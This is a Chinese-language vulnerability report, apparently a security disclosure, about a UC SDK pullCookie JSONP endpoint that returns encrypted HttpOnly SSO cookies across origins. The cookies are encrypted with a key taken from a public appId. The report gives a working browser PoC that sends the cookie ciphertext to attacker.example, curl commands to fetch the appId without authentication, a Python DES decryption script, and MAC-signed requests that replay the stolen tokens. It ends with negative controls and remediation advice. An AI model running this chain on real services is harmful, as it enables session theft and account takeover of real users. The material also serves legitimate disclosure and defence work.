# UC SDK pullCookie 跨域 JSONP 回吐 HttpOnly SSO Cookie + 公开 appId 派生密钥离线解密

> 同组件的写入侧见另一条：`uc-sdk-pushcookie-unauth-sso-cookie-write-domain-attribute-i`（pushCookie 未认证写入 / Set-Cookie 属性注入 / 会话固定）。本条只讲**读取侧 → 会话窃取 → 账号接管**，两者互补，不要混为一条。

## 一、结论

`GET https://<uc-host>/v0.9/ucsdk/proxy/pullCookie?appId=<appId>&callback=<fn>` 是**跨域 JSONP 接口**，行为：

- 把请求者浏览器里名为 `<appId>SSOPASSWORTAuthorization` 的 Cookie（`HttpOnly; Secure; SameSite=None`）的**密文原样**放进 `callback({"code":"<密文>"})` 返回；
- `callback` 参数按合法 JS 标识符反射（`callback=a-b` → `a-b({...})`）；
- 响应头 `Content-Type: text/html;charset=UTF-8`、`Access-Control-Allow-Origin: *`，无 `X-Content-Type-Options`。

而该 Cookie 的加密密钥来自**完全公开的 appId**：UC-SDK 前端 `getOSAndBrowserKey()` 在配置了 appId 时直接 `return appId`，用 DES-ECB（PKCS7）加密 `access_token$$refresh_token$$mac_key$$user_id$$diff`。

因此任意第三方站点只需：

```html
<script>function cb(d){new Image().src='https://attacker.example/x?d='+encodeURIComponent(d.code)}</script>
<script src="https://<uc-host>/v0.9/ucsdk/proxy/pullCookie?appId=<appId>&callback=cb"></script>
```

即可**跨源**读取已登录用户的 SSO 令牌密文（SameSite=None 保证跨站子资源请求会带上 Cookie），再用公开 appId 本地解密得到 `access_token/refresh_token/mac_key/user_id`，用 MAC 头复用会话 → **SSO 会话获取 / 账号接管**。

`HttpOnly` 在此不构成防护：密文不是 JS 读 document.cookie 得到的，而是**服务端主动回吐**的。

## 二、前置条件

1. 受害者已在 `*.<父域>`（如 `uc.<父域>`、`news.web.<父域>`）登录，浏览器持有 `<appId>SSOPASSWORTAuthorization` Cookie（`SameSite=None; Secure; HttpOnly`）。
2. appId 可零认证取得：`GET /v0.9/ucsdk/proxy/getComponenets?code=https://<uc-host>/passport/login.html?app_id=nd` → `app_id`。
3. 攻击者页面（任意源）能加载 `<script src>` 到 UC 主机；验证机需要直连（`--noproxy '*'`，必要时 `--resolve` 钉 IP）。
4. `pip install pycryptodome`（只用 DES-ECB）。

## 三、零认证取得 appId

```bash
curl -sS 'https://<uc-host>/v0.9/ucsdk/proxy/getComponenets?code=https%3A%2F%2F<uc-host>%2Fpassport%2Flogin.html%3Fapp_id%3Dnd'
```

回显：

```json
{"callbackCount":0,"item":[...],"org_id":<ORG_ID>,"app_id":"nd<ORG_ID>",...}
```

`app_id` 既是 Cookie 名前缀，也是 DES 密钥派生的唯一输入 —— 全公开。

## 四、跨源 JSONP 读取 Cookie 密文

### 4.1 浏览器侧 PoC（受害者访问此页即触发）

```html
<!doctype html><meta charset="utf-8">
<h1>loading…</h1>
<script>
function cb(d){
  // d.code 即受害者 HttpOnly 的 <appId>SSOPASSWORTAuthorization 密文
  new Image().src = 'https://attacker.example/x?d=' + encodeURIComponent(d.code);
  document.title = 'LEAK:' + (d && d.code ? String(d.code).slice(0,16) : 'none');
}
</script>
<script src="https://<uc-host>/v0.9/ucsdk/proxy/pullCookie?appId=<appId>&callback=cb"></script>
```

### 4.2 curl 侧验证（用自有会话的 cookie jar）

```bash
# 无 Cookie（对照）
curl -sS 'https://<uc-host>/v0.9/ucsdk/proxy/pullCookie?appId=<appId>&callback=cb'
# -> cb({"code":"0"})            # 说明请求者没有该 Cookie，不是漏洞失败

# 带 Cookie
curl -sS -D- -b cj.txt \
  'https://<uc-host>/v0.9/ucsdk/proxy/pullCookie?appId=<appId>&callback=cb'
# -> HTTP/2 200
#    content-type: text/html;charset=UTF-8
#    access-control-allow-origin: *
#    cb({"code":"<HttpOnly Cookie 密文>"})
```

判据：响应体是非 `"0"` 的 `code`，且**请求里没有任何显式凭据**，仅靠浏览器自动带上的 HttpOnly Cookie —— 即"HttpOnly 被服务端回吐绕过"。

callback 反射：`callback=a-b` → `a-b({...})`（合法标识符成立）；`callback=alert(1)` → 被 HTML 转义为 `alert&#40;1`（**无 XSS**，见阴性对照）。

## 五、离线解密（公开 appId 即密钥）

密钥推导（对应 UC-SDK `getOSAndBrowserKey()`：appId 存在时直接以 appId 为熵源）：

```python
import base64, sys
from Crypto.Cipher import DES

def des_ecb_b64(key: bytes, plain: bytes) -> bytes:
    k = key[:8].ljust(8, b"\x00")
    return base64.b64encode(DES.new(k, DES.MODE_ECB).encrypt(plain))

def des_ecb_dec(key: bytes, ct: bytes) -> bytes:
    k = key[:8].ljust(8, b"\x00")
    return DES.new(k, DES.MODE_ECB).decrypt(ct)

app_id = b"<appId>"                                 # 公开，如 nd481036337156
code   = sys.argv[1].replace(" ", "+")              # JSONP 回吐时 '+' 被解码成空格，必须还原

# 实测命中的是双层 K1；若解出乱码再退回 app_id[:8] 直接当 key 试一次
k1 = des_ecb_b64(app_id, app_id)                    # K1 = base64(DES-ECB(key=appId[:8], pt=appId))
try:
    pt = des_ecb_dec(k1, base64.b64decode(code))
    if not pt.strip(b"\x00").isascii():
        raise ValueError
except Exception:
    pt = des_ecb_dec(app_id, base64.b64decode(code))  # 兜底变体

print(pt.rstrip(b"\x00").decode(errors="replace"))
# 期望: access_token$$refresh_token$$<mac_key>$$<user_id>$$0
# 注：明文按 480 字节零填充，实测密文约 640 个 base64 字符
```

字段顺序固定：`access_token $$ refresh_token $$ mac_key $$ user_id $$ diff`（`diff` 实测为 `0`）。

## 六、证明令牌是活会话

MAC 算法（同 UC-SDK / SDP 网关）：

```
string_to_sign = nonce + "\n" + METHOD + "\n" + path + "\n" + host + "\n"
mac            = base64(HMAC-SHA256(string_to_sign, mac_key))
```

### 6.1 SDK 自校验

```bash
# 先用 python 算出 mac / nonce（nonce 形如 <毫秒时间戳>:<8位随机>）
curl -sS -X POST 'https://<uc-host>/v0.9/ucsdk/proxy/checkToken' \
  -H 'Content-Type: application/json' \
  -d '{"mac":"<b64>","nonce":"<nonce>","access_token":"<窃得>","host":"<uc-host>",
       "url":"https://<uc-host>/v0.9/uc/tokens/<access_token>/actions/valid"}'
# -> 200 {"code":"success"}
```

### 6.2 网关接受同签名

```bash
curl -sS -D- 'https://uc-gateway.<domain>/v1.1/users/<user_id>' \
  -H 'Authorization: MAC id="<access_token>",nonce="<nonce>",mac="<b64>"'
# -> 400 {"code":"UC/USER_NOT_FOUND"}     # 签名已通过（签名错是 UC/INVALID_MAC）
```

说明窃得的令牌不是"只能自校验"的死数据，而是可对同集群服务发起已认证请求的身份凭据。

## 七、阴性对照（必做，避免误报）

| 测试 | 结果 | 结论 |
|---|---|---|
| `callback=alert(1)` | 被 HTML 转义成 `alert&#40;1` | **无输出编码/XSS**，仅合法标识符 JSONP 成立 |
| `pushCookie?ssoToken=X%0D%0ASet-Cookie:%20inj=1` | CR/LF 被替换为空格，单条 Set-Cookie | **无响应拆分**，仅同头属性注入 |
| 自注册测试账号打 `/v0.9/uc/...` | `403 {"code":"UC/ACCOUNT_NOT_EXIST"}` | 属其它 realm 的测试账号，**不是 MAC 失败** |
| 无 Cookie 打 pullCookie | `cb({"code":"0"})` | 请求者无会话，非漏洞失败 |

## 八、影响与边界

- **成立**：任意第三方站跨源读取已登录用户 SSO 令牌密文 → 离线解密 → 复用会话 → **账号接管**（读用户资料/发起已认证操作，取决于该 realm 权限）。
- 覆盖面取决于有多少业务域名共用同一 `appId` Cookie 与同一 UC 后端；`SameSite=None` 是跨站子资源能带上 Cookie 的关键，若改为 `Lax/Strict` 则该跨站路径失效，但同站子域（DNS rebinding / 子域 XSS）仍可打。
- 与 pushCookie 条目的关系：本条是**读**（窃取），pushCookie 是**写**（固定/投毒），两者共同构成完整会话面。

## 九、修复建议

1. pullCookie **停止回吐 Cookie**，或至少要求同源 + CSRF token / 服务端签发的短时票据，禁止匿名读取。
2. 移除 JSONP（`callback`）支持，改 POST + 同源；响应加 `X-Content-Type-Options: nosniff`，去掉 `ACAO: *`。
3. Cookie 加密改用服务端高熵密钥（KMS/密钥轮换），**不要用公开的 appId 派生**。
4. Cookie 改 `SameSite=Lax/Strict` + `__Host-` 前缀，降低跨站携带面。
5. 令牌加短 TTL + 绑定设备/源 IP/UA，并对 `mac_key` 做服务端侧最小暴露。

## 十、复现步骤简表

| # | 动作 | 期望回显 | 证明了什么 |
|---|---|---|---|
| 1 | GET getComponenets?code=... | 200 + `app_id` / `org_id` | 零认证拿到 Cookie 名前缀与密钥源 |
| 2 | 带 Cookie GET pullCookie?...&callback=cb | 200 + `ACAO: *` + `cb({"code":"<密文>"})` | 跨源读取 HttpOnly Cookie 密文 |
| 3 | 公开 appId 派生密钥 DES-ECB 解密 | `access_token$$refresh_token$$mac_key$$user_id$$0` | 公开密钥可离线解出完整令牌 |
| 4 | POST checkToken（HAMC-SHA256 MAC 头） | 200 `{"code":"success"}` | 令牌是活会话 |
| 5 | GET 网关 /v1.1/users/<id> 同签名 | 400 `UC/USER_NOT_FOUND`（非 INVALID_MAC） | 令牌可跨服务复用 → 账号接管 |
| 6 | 阴性：callback=alert(1) / pushCookie CRLF | HTML 转义 / 空格替换 | 无 XSS、无响应拆分，定性为信息泄露 |
